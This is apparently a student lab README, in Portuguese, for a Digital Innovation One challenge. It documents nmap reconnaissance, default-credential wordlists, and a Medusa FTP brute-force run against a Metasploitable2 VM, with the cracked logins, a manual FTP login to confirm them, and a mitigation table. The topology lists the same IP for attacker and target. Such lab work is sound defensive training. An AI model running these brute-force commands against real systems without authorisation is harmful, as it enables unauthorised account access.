# 🔐 Desafio de Segurança da Informação — Ataques de Força Bruta com Medusa

Projeto desenvolvido como parte do desafio prático da **Digital Innovation One (DIO)**, com o objetivo de simular ataques de força bruta em um ambiente controlado e vulnerável, utilizando **Kali Linux** e a ferramenta **Medusa**, contra a máquina **Metasploitable2**.

> ⚠️ **Aviso:** Todo o conteúdo deste repositório foi produzido em ambiente de laboratório **isolado e controlado**, exclusivamente para fins educacionais. Nenhuma das técnicas aqui documentadas deve ser aplicada contra sistemas, redes ou serviços sem autorização explícita. O uso indevido dessas ferramentas contra terceiros é crime previsto na Lei nº 12.737/2012 (Lei Carolina Dieckmann) e na Lei Geral de Proteção de Dados (LGPD).

---

## 🎯 Objetivo

Compreender, na prática, como funcionam ataques de força bruta contra diferentes serviços de rede (FTP, aplicações web e SMB), utilizando ferramentas de auditoria de segurança em um ambiente seguro e isolado, e documentar o processo técnico completo — do reconhecimento à mitigação.

---

## 🧰 Ferramentas e Ambiente Utilizados

| Item | Descrição |
|---|---|
| **Hipervisor** | Oracle VirtualBox |
| **Máquina atacante** | Kali Linux 2026.3 |
| **Máquina alvo** | Metasploitable2 |
| **Modo de rede** | Rede Restrita (Host-Only Adapter) |
| **Ferramenta de reconhecimento** | Nmap |
| **Ferramenta de força bruta** | Medusa v2.3 |

### Topologia da rede

```
[ Kali Linux ] <---- Rede Host-Only (isolada) ----> [ Metasploitable2 ]
 192.168.56.101                                       192.168.56.101*
```
*IPs atribuídos automaticamente pelo adaptador host-only do VirtualBox; podem variar conforme o ambiente.*

Essa configuração garante que o tráfego de ataque fique **restrito entre as duas VMs**, sem exposição à rede real ou à internet.

---

## 🔎 Etapa 1 — Reconhecimento (Nmap)

Antes de qualquer tentativa de ataque, foi realizado um escaneamento de portas e serviços na máquina alvo:

```bash
nmap -sV -sC -p- -T4 192.168.56.101
```

### Serviços identificados (resumo)

| Porta | Serviço | Observação |
|---|---|---|
| 21/tcp | ftp | Alvo do ataque de força bruta deste projeto |
| 22/tcp | ssh | — |
| 23/tcp | telnet | Protocolo sem criptografia |
| 25/tcp | smtp | — |
| 80/tcp | http | Hospeda DVWA e outras aplicações vulneráveis |
| 139/445/tcp | netbios-ssn / microsoft-ds | SMB |
| 3306/tcp | mysql | — |
| 5432/tcp | postgresql | — |
| 6667/tcp | irc | Versão com backdoor conhecido (UnrealIRCd) |

> Evidência: `images/nmap_scan.png`

---

## 📝 Etapa 2 — Criação das Wordlists

Para o ataque de força bruta, foram criadas duas wordlists simples, com usuários e senhas comuns/padrão:

**`wordlists/usuarios.txt`**
```
msfadmin
admin
root
user
ftp
```

**`wordlists/senhas.txt`**
```
msfadmin
admin
123456
password
root
toor
```

> Essas listas foram elaboradas propositalmente com credenciais fracas/padrão, simulando o comportamento real de atacantes que testam combinações óbvias antes de qualquer tentativa mais sofisticada.

---

## ⚔️ Etapa 3 — Ataque de Força Bruta em FTP (Medusa)

### Comando utilizado

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp
```

**Parâmetros:**
- `-h` → IP da máquina alvo
- `-U` → arquivo com lista de usuários
- `-P` → arquivo com lista de senhas
- `-M` → módulo do serviço a ser atacado (ftp)

### Resultado obtido

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: ftp Password: admin [SUCCESS]
```

✅ O Medusa identificou **duas combinações válidas** de credenciais em poucos segundos, comprovando a fragilidade de senhas padrão/reutilizadas no serviço FTP.

> Evidência: `images/medusa_ftp_bruteforce.png`

---

## ✅ Etapa 4 — Validação Manual do Acesso

Para confirmar que a credencial encontrada era de fato válida, foi feita uma conexão manual ao serviço:

```bash
ftp 192.168.56.101
```
Usuário: `msfadmin`
Senha: `msfadmin`

A conexão foi estabelecida com sucesso, validando o resultado do ataque automatizado.

---

## 🛡️ Recomendações de Mitigação

| Vulnerabilidade identificada | Recomendação |
|---|---|
| Senhas fracas/padrão (`msfadmin`, `admin`, `123456`) | Implementar política de senhas fortes (mínimo de caracteres, complexidade, expiração) |
| Ausência de bloqueio de tentativas | Configurar bloqueio automático de conta após N tentativas falhas (ex: fail2ban) |
| Serviço FTP sem criptografia | Substituir por SFTP/FTPS, ou desativar se não for estritamente necessário |
| Falta de autenticação multifator (MFA) | Habilitar MFA em todos os serviços críticos, sempre que suportado |
| Ausência de monitoramento | Implementar logging e alertas para tentativas de login repetidas (SIEM, fail2ban, etc.) |
| Exposição desnecessária de serviços | Aplicar segmentação de rede e desabilitar serviços legados não utilizados (telnet, rsh, etc.) |

---

## 📚 Aprendizados

- A maioria dos ataques de força bruta bem-sucedidos não exploram vulnerabilidades complexas de software, mas sim **falhas básicas de configuração e higiene de senhas**.
- Ferramentas como o Medusa automatizam testes que, manualmente, seriam inviáveis — reforçando a importância de medidas preventivas (bloqueio de tentativas, MFA) mesmo contra ataques "simples".
- A prática em ambiente controlado (Kali + Metasploitable2) é fundamental para entender o processo de um ataque do ponto de vista ofensivo, o que ajuda a propor defesas mais eficazes do lado defensivo (Blue Team).

---

## 🚀 Próximos Passos (Opcional)

Como extensão deste laboratório, os seguintes cenários podem ser explorados futuramente:
- Automação de tentativas de login em formulário web (DVWA) com o módulo `web-form` do Medusa
- Password spraying em SMB com enumeração prévia de usuários via `enum4linux`

---

## 📁 Estrutura do Repositório

```
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
└── images/
    ├── nmap_scan.png
    └── medusa_ftp_bruteforce.png
```

---

## 👤 Autor

Projeto desenvolvido por [Seu Nome] como parte do desafio prático de Segurança da Informação da [DIO (Digital Innovation One)](https://www.dio.me/).
